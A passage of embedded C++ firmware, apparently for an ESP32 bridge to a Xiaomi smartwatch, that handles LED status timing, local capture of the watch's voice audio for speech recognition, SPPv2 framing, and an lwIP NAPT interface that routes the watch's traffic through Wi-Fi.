    getTrafficLedTiming(effectiveBps, newOnMs, newOffMs);

    // 档位变化或刚启动：开始新的亮灯周期
    if (newOnMs != gTrafficLedPhaseOnMs || newOffMs != gTrafficLedPhaseOffMs) {
      gTrafficLedPhaseOnMs = newOnMs;
      gTrafficLedPhaseOffMs = newOffMs;
      gTrafficLedCycleStartMs = now;
      gTrafficLedInOnPhase = true;
      if (!gLedOn) {
        gLedOn = true;
        digitalWrite(kHeartbeatLedPin, HIGH);
      }
      return;
    }

    // 档位不变：按当前周期计时翻转
    uint32_t phaseElapsed = now - gTrafficLedCycleStartMs;
    uint32_t currentPhaseDuration = gTrafficLedInOnPhase ? gTrafficLedPhaseOnMs : gTrafficLedPhaseOffMs;

    if (phaseElapsed >= currentPhaseDuration) {
      gTrafficLedInOnPhase = !gTrafficLedInOnPhase;
      gTrafficLedCycleStartMs = now;
      gLedOn = gTrafficLedInOnPhase;
      digitalWrite(kHeartbeatLedPin, gTrafficLedInOnPhase ? HIGH : LOW);
    }
    return;
  }

  // ===== 部分连接模式 =====
  // 模式切换：重置流量状态（避免下次进入流量模式时残留旧值）
  if (sLastMode != 2) {
    sLastMode = 2;
    gCurrentBps = 0;
    gTrafficSampleStartMs = 0;
    gTrafficSampleStartBytes = 0;
    gTrafficLedPhaseOnMs = 0;
    gTrafficLedPhaseOffMs = 0;
    gTrafficLedCycleStartMs = 0;
    gTrafficLedInOnPhase = true;
    sPartialCycleStartMs = 0;
    sPartialOnMs = 0;
    sPartialOffMs = 0;
    sPartialInOnPhase = true;
  }

  uint32_t onMs, offMs;
  if (wifiOk && !watchOk) {
    onMs = 3000; offMs = 1000;  // 只WiFi：亮3秒灭1秒
  } else if (!wifiOk && watchOk) {
    onMs = 5000; offMs = 2000;  // 只手表：亮5秒灭2秒
  } else {
    onMs = 1000; offMs = 1000;  // 都没连：亮1秒灭1秒
  }

  // 档位变化或首次进入：开始亮灯
  if (sPartialOnMs != onMs || sPartialOffMs != offMs) {
    sPartialOnMs = onMs;
    sPartialOffMs = offMs;
    sPartialCycleStartMs = millis();
    sPartialInOnPhase = true;
    if (!gLedOn) {
      gLedOn = true;
      digitalWrite(kHeartbeatLedPin, HIGH);
    }
    return;
  }

  uint32_t now2 = millis();
  uint32_t phaseElapsed = now2 - sPartialCycleStartMs;
  uint32_t currentPhaseDuration = sPartialInOnPhase ? sPartialOnMs : sPartialOffMs;

  if (phaseElapsed >= currentPhaseDuration) {
    sPartialInOnPhase = !sPartialInOnPhase;
    sPartialCycleStartMs = now2;
    gLedOn = sPartialInOnPhase;
    digitalWrite(kHeartbeatLedPin, sPartialInOnPhase ? HIGH : LOW);
  }
}

constexpr size_t kWatchStreamPacketMax = 512;
constexpr size_t kWatchStreamPacketCountMax = 256;
constexpr char kWatchStreamCapturePath[] = "/watch_stream.packets";
constexpr uint32_t kWatchAsrSampleRate = 16000;
constexpr uint16_t kWatchAsrChannels = 1;
constexpr size_t kWatchAsrPcmMaxBytes = 480000; // 15 s @ 16 kHz mono PCM16
constexpr size_t kWatchOpusSubframeBytes = 80;
constexpr size_t kWatchOpusAggregateBytes = 400;
constexpr size_t kWatchAsrTaskStackBytes = 48 * 1024;
static size_t gWatchStreamCaptureLength = 0;
static size_t gWatchStreamPacketCount = 0;
static bool gWatchStreamCaptureActive = false;
static bool gWatchStreamCaptureTruncated = false;
static uint32_t gWatchStreamCaptureRxDroppedStart = 0;
static bool gWatchStreamCaptureFsReady = false;
static bool gWatchStreamCaptureFileFailed = false;
static File gWatchStreamCaptureFile;
static uint8_t gWatchStreamExportPacket[kWatchStreamPacketMax];
static uint8_t gWatchStreamExportBase64[4 * ((kWatchStreamPacketMax + 2) / 3) + 1];

void markXiaoAiProgress(const char* reason) {
  gXiaoAiLastProgressMs = millis();
  if (reason) {
    Serial.printf("XIAOAI_PROGRESS session=%lu reason=%s audio_ms=%lu partials=%lu\n",
                  static_cast<unsigned long>(gXiaoAiActiveSessionId), reason,
                  static_cast<unsigned long>(gXiaoAiAudioMs),
                  static_cast<unsigned long>(gXiaoAiPartialSentCount));
  }
}

void beginXiaoAiSession() {
  ++gXiaoAiSessionSerial;
  if (gXiaoAiSessionSerial == 0) ++gXiaoAiSessionSerial;
  gXiaoAiActiveSessionId = gXiaoAiSessionSerial;
  gXiaoAiSessionActive = true;
  gXiaoAiFinalSent = false;
  gXiaoAiSessionStartedMs = millis();
  gXiaoAiLastProgressMs = gXiaoAiSessionStartedMs;
  gXiaoAiAudioMs = 0;
  gXiaoAiNextPartialAudioMs = kXiaoAiRollingFirstAudioMs;
  gXiaoAiFinalAsrPending = false;
  gXiaoAiFinalPendingSessionId = 0;
  gXiaoAiAwaitAssistant = false;
  gXiaoAiAssistantDoneSessionId = 0;
  gXiaoAiPartialSentCount = 0;
  gXiaoAiLastPartial[0] = '\0';
  gXiaoAiStartPending = true;
  gXiaoAiEndPending = false;
  gXiaoAiEndDueMs = 0;
  Serial.printf("XIAOAI_SESSION_BEGIN session=%lu timely_start_target_ms=500 rolling_first_ms=%lu rolling_interval_ms=%lu no_progress_timeout_ms=%lu\n",
                static_cast<unsigned long>(gXiaoAiActiveSessionId),
                static_cast<unsigned long>(kXiaoAiRollingFirstAudioMs),
                static_cast<unsigned long>(kXiaoAiRollingIntervalMs),
                static_cast<unsigned long>(kXiaoAiNoProgressTimeoutMs));
}

void finishXiaoAiSession(const char* reason) {
  Serial.printf("XIAOAI_SESSION_END session=%lu reason=%s elapsed_ms=%lu partials=%lu\n",
                static_cast<unsigned long>(gXiaoAiActiveSessionId), reason ? reason : "unknown",
                static_cast<unsigned long>(millis() - gXiaoAiSessionStartedMs),
                static_cast<unsigned long>(gXiaoAiPartialSentCount));
  gXiaoAiSessionActive = false;
  gXiaoAiStartPending = false;
  gXiaoAiEndPending = false;
  gXiaoAiFinalAsrPending = false;
  gXiaoAiAwaitAssistant = false;
}

bool copySpiffsFile(const char* sourcePath, const char* destinationPath) {
  if (!sourcePath || !destinationPath || !gWatchStreamCaptureFsReady) return false;
  File source = SPIFFS.open(sourcePath, FILE_READ);
  if (!source) return false;
  SPIFFS.remove(destinationPath);
  File destination = SPIFFS.open(destinationPath, FILE_WRITE);
  if (!destination) { source.close(); return false; }
  uint8_t buffer[512];
  bool ok = true;
  while (source.available()) {
    const size_t got = source.read(buffer, sizeof(buffer));
    if (!got) break;
    if (destination.write(buffer, got) != got) { ok = false; break; }
  }
  destination.flush();
  source.close();
  destination.close();
  if (!ok) SPIFFS.remove(destinationPath);
  return ok;
}

void buildSessionAsrPaths(uint32_t sessionId, bool finalResult,
                          char* packetPath, size_t packetCapacity,
                          char* wavPath, size_t wavCapacity) {
  snprintf(packetPath, packetCapacity, finalResult ? "/asr_%08lx_f.pkt" : "/asr_%08lx_p.pkt",
           static_cast<unsigned long>(sessionId));
  snprintf(wavPath, wavCapacity, finalResult ? "/asr_%08lx_f.wav" : "/asr_%08lx_p.wav",
           static_cast<unsigned long>(sessionId));
}

void emitWatchRawTrace(const SppV2Frame& frame) {
  if (!gWatchRawTraceEnabled) return;
  const uint8_t channel = frame.payloadLength >= 1 ? (frame.payload[0] & 0x0f) : 0xff;
  const uint8_t opcode = frame.payloadLength >= 2 ? frame.payload[1] : 0xff;
  Serial.printf("WATCH_RAW_FRAME type=%u seq=%u bytes=%u channel=%u opcode=%u\n",
                static_cast<unsigned>(frame.type), static_cast<unsigned>(frame.sequence),
                static_cast<unsigned>(frame.payloadLength), static_cast<unsigned>(channel),
                static_cast<unsigned>(opcode));
}

void beginWatchStreamCapture(uint16_t mode) {
  if (gWatchStreamCaptureFile) gWatchStreamCaptureFile.close();
  // Mount SPIFFS lazily here instead of in setup(): the mount costs heap that
  // the Bluetooth controller init needs up front.
  if (!gWatchStreamCaptureFsReady) gWatchStreamCaptureFsReady = SPIFFS.begin(true);
  beginXiaoAiSession();
  gWatchStreamCaptureLength = 0;
  gWatchStreamPacketCount = 0;
  gWatchStreamCaptureActive = true;
  gWatchStreamCaptureTruncated = false;
  gWatchStreamCaptureRxDroppedStart = watchRxDroppedBytes;
  gWatchStreamCaptureFileFailed = !gWatchStreamCaptureFsReady;
  if (!gWatchStreamCaptureFileFailed) {
    SPIFFS.remove(kWatchStreamCapturePath);
    gWatchStreamCaptureFile = SPIFFS.open(kWatchStreamCapturePath, FILE_WRITE);
    gWatchStreamCaptureFileFailed = !gWatchStreamCaptureFile;
  }
  Serial.printf("WATCH_STREAM_CAPTURE_BEGIN mode=%u private_local_only=true\n", static_cast<unsigned>(mode));
}

void appendWatchStreamPacket(const uint8_t* data, size_t length) {
  if (!gWatchStreamCaptureActive || !data || length == 0) return;
  if (length > kWatchStreamPacketMax || gWatchStreamPacketCount >= kWatchStreamPacketCountMax) {
    gWatchStreamCaptureTruncated = true;
    return;
  }
  const uint8_t lengthBytes[] = {
      static_cast<uint8_t>((length >> 8) & 0xff), static_cast<uint8_t>(length & 0xff)};
  if (gWatchStreamCaptureFileFailed || !gWatchStreamCaptureFile ||
      gWatchStreamCaptureFile.write(lengthBytes, sizeof(lengthBytes)) != sizeof(lengthBytes) ||
      gWatchStreamCaptureFile.write(data, length) != length) {
    gWatchStreamCaptureFileFailed = true;
    gWatchStreamCaptureTruncated = true;
    return;
  }
  ++gWatchStreamPacketCount;
  gWatchStreamCaptureLength += length;
  if (length >= kWatchOpusSubframeBytes && (length % kWatchOpusSubframeBytes) == 0) {
    gXiaoAiAudioMs += static_cast<uint32_t>((length / kWatchOpusSubframeBytes) * 20u);
  }
}

void exportWatchStreamCapture() {
  if (!gWatchStreamCaptureFsReady || gWatchStreamCaptureFileFailed) return;
  File capture = SPIFFS.open(kWatchStreamCapturePath, FILE_READ);
  if (!capture) {
    Serial.println("WATCH_STREAM_EXPORT_OPEN_FAILED");
    return;
  }
  size_t index = 0;
  while (capture.available()) {
    uint8_t lengthBytes[2]{};
    if (capture.read(lengthBytes, sizeof(lengthBytes)) != sizeof(lengthBytes)) {
      Serial.println("WATCH_STREAM_EXPORT_LENGTH_FAILED");
      break;
    }
    const size_t length = (static_cast<size_t>(lengthBytes[0]) << 8) | lengthBytes[1];
    if (length == 0 || length > kWatchStreamPacketMax ||
        capture.read(gWatchStreamExportPacket, length) != static_cast<int>(length)) {
      Serial.println("WATCH_STREAM_EXPORT_READ_FAILED");
      break;
    }
    size_t encodedLength = 0;
    if (mbedtls_base64_encode(gWatchStreamExportBase64, sizeof(gWatchStreamExportBase64) - 1,
                              &encodedLength, gWatchStreamExportPacket, length) != 0) {
      Serial.println("WATCH_STREAM_EXPORT_ENCODE_FAILED");
      break;
    }
    gWatchStreamExportBase64[encodedLength] = 0;
    Serial.printf("WATCH_STREAM_FILE_PACKET index=%u bytes=%u b64=%s\n",
                  static_cast<unsigned>(index), static_cast<unsigned>(length),
                  gWatchStreamExportBase64);
    Serial.flush();
    ++index;
    delay(1);
  }
  capture.close();
  mbedtls_platform_zeroize(gWatchStreamExportPacket, sizeof(gWatchStreamExportPacket));
  mbedtls_platform_zeroize(gWatchStreamExportBase64, sizeof(gWatchStreamExportBase64));
  Serial.printf("WATCH_STREAM_EXPORT_END packets=%u\n", static_cast<unsigned>(index));
}

void emitWatchStreamCapture() {
  if (!gWatchStreamCaptureActive) return;
  gWatchStreamCaptureActive = false;
  if (gWatchStreamCaptureFile) gWatchStreamCaptureFile.close();
  // The observed 5-10 s offline timeout is a post-utterance assistant wait,
  // not a safe reason to terminate a long utterance while ch3 audio is still
  // arriving. Arm the local no-progress deadline from microphone END.
  gXiaoAiLastProgressMs = millis();
  Serial.printf("XIAOAI_POST_AUDIO_WAIT_ARMED session=%lu timeout_ms=%lu\n",
                static_cast<unsigned long>(gXiaoAiActiveSessionId),
                static_cast<unsigned long>(kXiaoAiNoProgressTimeoutMs));
  const bool captureOk = !gWatchStreamCaptureTruncated && !gWatchStreamCaptureFileFailed &&
                         watchRxDroppedBytes == gWatchStreamCaptureRxDroppedStart &&
                         gWatchStreamPacketCount > 0;
  Serial.printf("WATCH_STREAM_CAPTURE_END bytes=%u packets=%u truncated=%s rx_dropped=%lu encoding=opus_aggregate\n",
                static_cast<unsigned>(gWatchStreamCaptureLength),
                static_cast<unsigned>(gWatchStreamPacketCount),
                gWatchStreamCaptureTruncated ? "true" : "false",
                static_cast<unsigned long>(watchRxDroppedBytes - gWatchStreamCaptureRxDroppedStart));
  if (serialAudioExport) exportWatchStreamCapture();
  if (captureOk && gWatchStreamCaptureFsReady) {
    const uint32_t sessionId = gXiaoAiActiveSessionId;
    buildSessionAsrPaths(sessionId, true, gXiaoAiFinalPacketPath, sizeof(gXiaoAiFinalPacketPath),
                         gXiaoAiFinalWavPath, sizeof(gXiaoAiFinalWavPath));
    SPIFFS.remove(gXiaoAiFinalPacketPath);
    SPIFFS.remove(gXiaoAiFinalWavPath);
    if (SPIFFS.rename(kWatchStreamCapturePath, gXiaoAiFinalPacketPath)) {
      if (!scheduleWatchAsrJob(gXiaoAiFinalPacketPath, gXiaoAiFinalWavPath, true, sessionId)) {
        gXiaoAiFinalAsrPending = true;
        gXiaoAiFinalPendingSessionId = sessionId;
        Serial.printf("WATCH_ASR_FINAL_DEFERRED session=%lu busy=true\n", static_cast<unsigned long>(sessionId));
      }
    } else {
      Serial.println("WATCH_ASR_SNAPSHOT_FAILED");
    }
  } else {
    Serial.println("WATCH_ASR_SKIPPED capture_invalid=true");
  }
  gWatchStreamCaptureLength = 0;
  gWatchStreamPacketCount = 0;
  gWatchStreamCaptureTruncated = false;
}

void handleWatchStreamData(const uint8_t* data, size_t length) {
  if (!data || length < 2) return;
  const uint16_t type = static_cast<uint16_t>((static_cast<uint16_t>(data[0]) << 8) | data[1]);
  if (type == 1 && length >= 6) {
    const uint16_t declared = static_cast<uint16_t>((static_cast<uint16_t>(data[2]) << 8) | data[3]);
    const uint16_t mode = static_cast<uint16_t>((static_cast<uint16_t>(data[4]) << 8) | data[5]);
    if (declared == 2) beginWatchStreamCapture(mode);
    return;
  }
  if (type == 2 && length >= 4 && gWatchStreamCaptureActive) {
    const uint16_t declared = static_cast<uint16_t>((static_cast<uint16_t>(data[2]) << 8) | data[3]);
    if (declared <= length - 4) appendWatchStreamPacket(data + 4, declared);
    else gWatchStreamCaptureTruncated = true;
    return;
  }
  if (type == 4) emitWatchStreamCapture();
}

// Xiaomi SPPv2 uses an 8-bit transport sequence. The real-device failure
// pattern is consistent with an already-used sequence being transport-ACKed
// but not delivered again to the QuickApp message channel after wrap. Renew
// the authenticated SPPv2 session before the 8-bit sequence can wrap.
constexpr uint8_t kBenchSppRenewAtSequence = 250;
static bool gBenchSessionRenewalEnabled = false;
static uint8_t gBenchSessionSecret[16]{};
static uint8_t gBenchSessionEncKey[16]{};
static uint8_t gBenchSessionDecKey[16]{};
static uint32_t gBenchSessionRenewals = 0;

void logStackHighWater(const char* stage) {
  const UBaseType_t words = uxTaskGetStackHighWaterMark(nullptr);
  Serial.printf("STACK_HIGH_WATER stage=%s words=%u approx_bytes=%u rx_dropped=%lu\n",
                stage ? stage : "unknown",
                static_cast<unsigned>(words),
                static_cast<unsigned>(words * sizeof(StackType_t)),
                static_cast<unsigned long>(watchRxDroppedBytes));
}

uint16_t crc16Arc(const uint8_t* bytes, size_t length) {
  uint16_t crc = 0;
  for (size_t i = 0; i < length; ++i) {
    crc ^= bytes[i];
    for (uint8_t bit = 0; bit < 8; ++bit) crc = (crc & 1) ? static_cast<uint16_t>((crc >> 1) ^ 0xa001) : static_cast<uint16_t>(crc >> 1);
  }
  return crc;
}

bool writeWatchBytes(const uint8_t* bytes, size_t length) {
  gWatchTxBytes += length;  // 流量统计
  // Diagnostic/production candidate: BluetoothSerial already queues packets,
  // coalesces them into its internal SPP_TX_MAX buffer, and waits for the IDF
  // SPP write-complete/congestion events in its TX task. Sending an entire
  // Hoshino SPP frame as one queued packet avoids dozens of heap allocations
  // and queue operations caused by the legacy 16-byte segmentation.
  if (gSppTxCoalesced) {
    return watchBt.write(bytes, length) == length;
  }
  for (size_t offset = 0; offset < length; offset += kSppWriteChunkBytes) {
    const size_t chunkLength = min(kSppWriteChunkBytes, length - offset);
    if (watchBt.write(bytes + offset, chunkLength) != chunkLength) return false;
    if (offset + chunkLength < length) delay(5);
  }
  return true;
}

// Large protocol workspaces are allocated lazily, right after the Bluetooth
// controller has finished initialising, so they never starve the Bluetooth
// init path of heap. Called again on demand as a nullptr-safe guard.
// Only the two SPP frame buffers (needed for auth) are allocated here; the
// four QuickApp/network workspaces are allocated later, after auth succeeds,
// so the RFCOMM connect path still has plenty of heap.
bool ensureScratchBuffers() {
  if (gSppTxFrame) return true;
  gSppTxFrame = static_cast<uint8_t*>(malloc(8 + kSppV2PayloadMax));
  gSppRxFrame = static_cast<uint8_t*>(malloc(8 + kSppV2PayloadMax));
  gRawCommandPayloadScratch = static_cast<uint8_t*>(malloc(kSppV2PayloadMax));
  gEncryptedPayloadScratch = static_cast<uint8_t*>(malloc(kSppV2PayloadMax));
  if (!gSppTxFrame || !gSppRxFrame || !gRawCommandPayloadScratch ||
      !gEncryptedPayloadScratch) {
    Serial.println("HOSHINO_SCRATCH_MALLOC_FAILED");
    return false;
  }
  Serial.printf("HOSHINO_CORE_SCRATCH_ALLOCATED free=%lu\n",
                static_cast<unsigned long>(ESP.getFreeHeap()));
  return true;
}

// Allocates the two QuickApp message workspaces. Invoked after auth succeeds
// and as a lazy guard at the top of every consumer that needs them.
bool ensureAppScratchBuffers() {
  if (gQuickAppMessageScratch) return true;
  gQuickAppMessageScratch = static_cast<uint8_t*>(malloc(kSppV2PayloadMax));
  gQuickAppThirdpartyScratch = static_cast<uint8_t*>(malloc(kSppV2PayloadMax));
  if (!gQuickAppMessageScratch || !gQuickAppThirdpartyScratch) {
    Serial.println("HOSHINO_APP_SCRATCH_MALLOC_FAILED");
    return false;
  }
  Serial.printf("HOSHINO_APP_SCRATCH_ALLOCATED free=%lu\n",
                static_cast<unsigned long>(ESP.getFreeHeap()));
  return true;
}

bool writeSppV2Frame(uint8_t type, uint8_t sequence, const uint8_t* payload, size_t payloadLength) {
  if (payloadLength > kSppV2PayloadMax) return false;
  if (!ensureScratchBuffers()) return false;
  uint8_t* frame = gSppTxFrame;
  const uint16_t checksum = crc16Arc(payload, payloadLength);
  frame[0] = 0xa5; frame[1] = 0xa5; frame[2] = type & 0x0f; frame[3] = sequence;
  frame[4] = static_cast<uint8_t>(payloadLength & 0xff); frame[5] = static_cast<uint8_t>(payloadLength >> 8);
  frame[6] = static_cast<uint8_t>(checksum & 0xff); frame[7] = static_cast<uint8_t>(checksum >> 8);
  if (payloadLength > 0) memcpy(frame + 8, payload, payloadLength);
  return writeWatchBytes(frame, payloadLength + 8);
}

err_t watchNetworkOutput(struct netif*, struct pbuf* packet, const ip4_addr_t*) {
  if (!gWatchNetworkTxQueue || !gWatchNetworkTxEnqueueScratch || !packet ||
      packet->tot_len == 0 || packet->tot_len > kWatchNetworkPacketMax) {
    ++gWatchNetworkDroppedPackets;
    Serial.printf("WATCH_RETURN_DROP stage=invalid len=%u\n", static_cast<unsigned>(packet ? packet->tot_len : 0));
    return ERR_BUF;
  }
  // Return-path tracer: this callback means the response reached the watch netif
  // (internet -> WiFi STA -> NAPT reverse -> watch netif).
  Serial.printf("WATCH_RETURN_FROM_LWIP len=%u\n", static_cast<unsigned>(packet->tot_len));
  gWatchNetworkTxEnqueueScratch->length = static_cast<uint16_t>(packet->tot_len);
  if (pbuf_copy_partial(packet, gWatchNetworkTxEnqueueScratch->bytes, packet->tot_len, 0) != packet->tot_len ||
      xQueueSend(gWatchNetworkTxQueue, gWatchNetworkTxEnqueueScratch, 0) != pdTRUE) {
    ++gWatchNetworkDroppedPackets;
    Serial.printf("WATCH_RETURN_DROP stage=queue_full len=%u\n", static_cast<unsigned>(packet->tot_len));
    return ERR_BUF;
  }
  ++gWatchNetworkTxPackets;
  Serial.printf("WATCH_RETURN_ENQUEUED len=%u\n", static_cast<unsigned>(packet->tot_len));
  return ERR_OK;
}

err_t initWatchNetworkNetif(struct netif* network) {
  if (!network) return ERR_ARG;
  network->name[0] = 'w';
  network->name[1] = 't';
  network->output = watchNetworkOutput;
  network->mtu = kWatchNetworkMtu;
  network->flags = NETIF_FLAG_BROADCAST;
  return ERR_OK;
}

// Helper: send a raw bootstrap protobuf message to the watch.
static void doBootstrap(const uint8_t encKey[16], uint8_t& seq,
                         const char* data, size_t len,
                         const char* label) {
  if (!encKey || !data || !len || !label) return;
  // data is a char* literal, cast to uint8_t*
  const uint8_t txSequence = seq;
  if (sendEncryptedWatchPb(seq, encKey,
                           reinterpret_cast<const uint8_t*>(data), len)) {
    Serial.printf("%s OK seq=%u\n", label, static_cast<unsigned>(txSequence));
  } else {
    Serial.printf("%s FAIL seq=%u\n", label, static_cast<unsigned>(txSequence));
  }
}

void setupWatchNetworkProxyInTcpip(void*) {
  ip4_addr_t address{}, netmask{}, gateway{};
  IP4_ADDR(&address, 10, 1, 10, 1);
  IP4_ADDR(&netmask, 255, 255, 255, 0);
  // CRITICAL: gateway MUST be 0.0.0.0. Passing a non-zero gateway here makes
  // lwIP install this watch netif as the DEFAULT route, which then overrides
  // the WiFi STA default route (0.0.0.0/0 -> 192.168.31.1). Result: DNS from
  // the watch hits ip4_forward -> ip4_route_src returns NULL -> IP4_FWD_NOROUTE.
  IP4_ADDR(&gateway, 0, 0, 0, 0);

  // Dump current netif list BEFORE adding the watch netif.
  {
    Serial.printf("NETIF_LIST_BEFORE default=%s\n", ::netif_default ? "set" : "NULL");
    for (struct netif* n = netif_list; n != NULL; n = n->next) {
      Serial.printf("  netif %c%c ip=%d.%d.%d.%d gw=%d.%d.%d.%d up=%d link=%d\n",
                    n->name[0], n->name[1],
                    ip4_addr1(netif_ip4_addr(n)), ip4_addr2(netif_ip4_addr(n)),
                    ip4_addr3(netif_ip4_addr(n)), ip4_addr4(netif_ip4_addr(n)),
                    ip4_addr1(netif_ip4_gw(n)), ip4_addr2(netif_ip4_gw(n)),
                    ip4_addr3(netif_ip4_gw(n)), ip4_addr4(netif_ip4_gw(n)),
                    netif_is_up(n) ? 1 : 0, netif_is_link_up(n) ? 1 : 0);
    }
  }

  if (!gWatchNetworkNetif || !netif_add(gWatchNetworkNetif, &address, &netmask, &gateway,
                 nullptr, initWatchNetworkNetif, tcpip_input)) {
    gWatchNetworkInitResult = ERR_IF;
  } else {
    netif_set_up(gWatchNetworkNetif);
    netif_set_link_up(gWatchNetworkNetif);
    ip_napt_enable(ip4_addr_get_u32(netif_ip4_addr(gWatchNetworkNetif)), 1);
    gWatchNetworkInitResult = ERR_OK;
  }

  {
    Serial.printf("NETIF_LIST_AFTER default=%s default_ip=%d.%d.%d.%d\n",
                  ::netif_default ? "set" : "NULL",
                  ::netif_default ? ip4_addr1(netif_ip4_addr(::netif_default)) : 0,
                  ::netif_default ? ip4_addr2(netif_ip4_addr(::netif_default)) : 0,
                  ::netif_default ? ip4_addr3(netif_ip4_addr(::netif_default)) : 0,
                  ::netif_default ? ip4_addr4(netif_ip4_addr(::netif_default)) : 0);
  }
  if (gWatchNetworkInitDone) xSemaphoreGive(gWatchNetworkInitDone);
}

void repairWatchInternetRouteInTcpip(void*) {
  struct netif* sta = nullptr;
  for (struct netif* n = netif_list; n != nullptr; n = n->next) {
    if (n == gWatchNetworkNetif) continue;
    if (!netif_is_up(n) || !netif_is_link_up(n)) continue;
    const ip4_addr_t* ip = netif_ip4_addr(n);
    const ip4_addr_t* gw = netif_ip4_gw(n);
    if (!ip || !gw || ip4_addr_isany_val(*ip) || ip4_addr_isany_val(*gw)) continue;
    // SoftAP has no upstream gateway; the first up netif with both an IPv4
    // address and a non-zero gateway is the Wi-Fi STA uplink we want.
    sta = n;
    break;
  }

  if (sta != nullptr) {
    if (::netif_default != sta) netif_set_default(sta);
    if (gWatchNetworkNetif && netif_is_up(gWatchNetworkNetif)) {
      // Re-enable NAPT after STA comes up. This is idempotent and also repairs
      // cases where the early NAPT setup happened before an uplink existed.
      ip_napt_enable(ip4_addr_get_u32(netif_ip4_addr(gWatchNetworkNetif)), 1);
    }
    gWatchInternetRouteReady = true;
    Serial.printf("WATCH_INET_ROUTE_READY sta=%c%c ip=%d.%d.%d.%d gw=%d.%d.%d.%d default=%c%c napt=true\n",
                  sta->name[0], sta->name[1],
                  ip4_addr1(netif_ip4_addr(sta)), ip4_addr2(netif_ip4_addr(sta)),
                  ip4_addr3(netif_ip4_addr(sta)), ip4_addr4(netif_ip4_addr(sta)),
                  ip4_addr1(netif_ip4_gw(sta)), ip4_addr2(netif_ip4_gw(sta)),
                  ip4_addr3(netif_ip4_gw(sta)), ip4_addr4(netif_ip4_gw(sta)),
                  ::netif_default ? ::netif_default->name[0] : '?',
                  ::netif_default ? ::netif_default->name[1] : '?');
  } else {
    gWatchInternetRouteReady = false;
    Serial.println("WATCH_INET_ROUTE_MISSING reason=no_sta_ipv4_gateway");
  }
  gWatchInternetRouteRepairPending = false;
}

void requestWatchInternetRouteRepair() {
  if (gWatchInternetRouteRepairPending || gWatchInternetRouteReady) return;
  gWatchInternetRouteRepairPending = true;
  const err_t result = tcpip_callback(repairWatchInternetRouteInTcpip, nullptr);
  if (result != ERR_OK) {
    gWatchInternetRouteRepairPending = false;
    Serial.printf("WATCH_INET_ROUTE_CALLBACK_FAILED err=%d\n", static_cast<int>(result));
  }
}

void serviceWatchInternetUplink() {
  if (ssid.isEmpty()) return;
  const int status = static_cast<int>(WiFi.status());
  if (status != gWatchLastWifiStatus) {
    gWatchLastWifiStatus = status;
    Serial.printf("WATCH_WIFI_STATUS status=%d ip=%s free=%lu largest=%lu\n",
                  status, WiFi.localIP().toString().c_str(),
                  static_cast<unsigned long>(ESP.getFreeHeap()),
                  static_cast<unsigned long>(ESP.getMaxAllocHeap()));
  }

  if (status == static_cast<int>(WL_CONNECTED)) {
    gWatchWifiRetryFailCount = 0;
    requestWatchInternetRouteRepair();
    return;
  }

  gWatchInternetRouteReady = false;
  const uint32_t now = millis();
  const uint32_t retryDelayMs = getReconnectBackoffMs(gWatchWifiRetryFailCount);
  if (gWatchLastWifiBeginMs != 0 &&
      static_cast<uint32_t>(now - gWatchLastWifiBeginMs) < retryDelayMs) return;

  Serial.printf("WATCH_WIFI_RETRY status=%d delay=%lu fail=%lu free=%lu largest=%lu\n",
                status,
                static_cast<unsigned long>(retryDelayMs),
                static_cast<unsigned long>(gWatchWifiRetryFailCount),
                static_cast<unsigned long>(ESP.getFreeHeap()),
                static_cast<unsigned long>(ESP.getMaxAllocHeap()));
  WiFi.persistent(false);
  WiFi.setAutoReconnect(true);
  // Do not erase credentials from NVS; simply restart STA association.
  WiFi.disconnect(false, false);
  WiFi.mode(WIFI_STA);
  WiFi.begin(ssid.c_str(), wifiPass.c_str());
  gWatchLastWifiBeginMs = now;
  if (gWatchWifiRetryFailCount < kReconnectBackoffCount) {
    gWatchWifiRetryFailCount++;
  }
}

bool setupWatchNetworkProxy() {
  gWatchInternetRouteReady = false;
  gWatchInternetRouteRepairPending = false;
  if (gWatchNetworkReady) return true;
  if (!gWatchNetworkNetif) gWatchNetworkNetif = static_cast<struct netif*>(calloc(1, sizeof(struct netif)));
  if (!gWatchNetworkTxEnqueueScratch) gWatchNetworkTxEnqueueScratch = static_cast<WatchNetworkPacket*>(calloc(1, sizeof(WatchNetworkPacket)));
  if (!gWatchNetworkTxDrainScratch) gWatchNetworkTxDrainScratch = static_cast<WatchNetworkPacket*>(calloc(1, sizeof(WatchNetworkPacket)));
  if (!gWatchNetworkNetif || !gWatchNetworkTxEnqueueScratch || !gWatchNetworkTxDrainScratch) {
    Serial.println("WATCH_NETWORK_PROXY_INIT_FAILED stage=buffers");
    return false;
  }
  if (!gWatchNetworkTxQueue) {
    gWatchNetworkTxQueue = xQueueCreate(kWatchNetworkTxQueueDepth, sizeof(WatchNetworkPacket));
  }
  if (!gWatchNetworkTxQueue) {
    Serial.println("WATCH_NETWORK_PROXY_INIT_FAILED stage=queue");
    return false;
  }
  if (!gWatchNetworkInitDone) gWatchNetworkInitDone = xSemaphoreCreateBinary();
  if (!gWatchNetworkInitDone) {
    Serial.println("WATCH_NETWORK_PROXY_INIT_FAILED stage=semaphore");
    return false;
  }
  gWatchNetworkInitResult = ERR_INPROGRESS;
  const err_t callbackResult = tcpip_callback(setupWatchNetworkProxyInTcpip, nullptr);
  if (callbackResult != ERR_OK || xSemaphoreTake(gWatchNetworkInitDone, pdMS_TO_TICKS(3000)) != pdTRUE ||
      gWatchNetworkInitResult != ERR_OK) {
    Serial.printf("WATCH_NETWORK_PROXY_INIT_FAILED stage=tcpip callback=%d result=%d\n",
                  static_cast<int>(callbackResult), static_cast<int>(gWatchNetworkInitResult));
    return false;
  }
  gWatchNetworkReady = true;
  Serial.printf("WATCH_NETWORK_PROXY_READY ip=10.1.10.1 watch=10.1.10.2 mtu=%u napt=true\n",
                static_cast<unsigned>(kWatchNetworkMtu));
  return true;
}

void resetWatchNetworkSessionQueue() {
  if (gWatchNetworkTxQueue) xQueueReset(gWatchNetworkTxQueue);
}

bool injectWatchNetworkPacket(const uint8_t* bytes, size_t length) {
  if (!gWatchNetworkReady || !bytes || length < 20 || length > kWatchNetworkPacketMax || (bytes[0] >> 4) != 4) {
    ++gWatchNetworkDroppedPackets;
    return false;
  }
  // Use PBUF_LINK (not PBUF_RAW) so the pbuf reserves room for the Ethernet
  // header. When ip4_forward() hands this packet to etharp_output(), it calls
  // pbuf_header(q, -SIZEOF_ETH_HDR) to prepend the Ethernet header; a PBUF_RAW
  // pbuf has no such headroom and etharp_output returns ERR_BUF (-2), so the
  // packet is never actually transmitted. This was the return-path root cause.
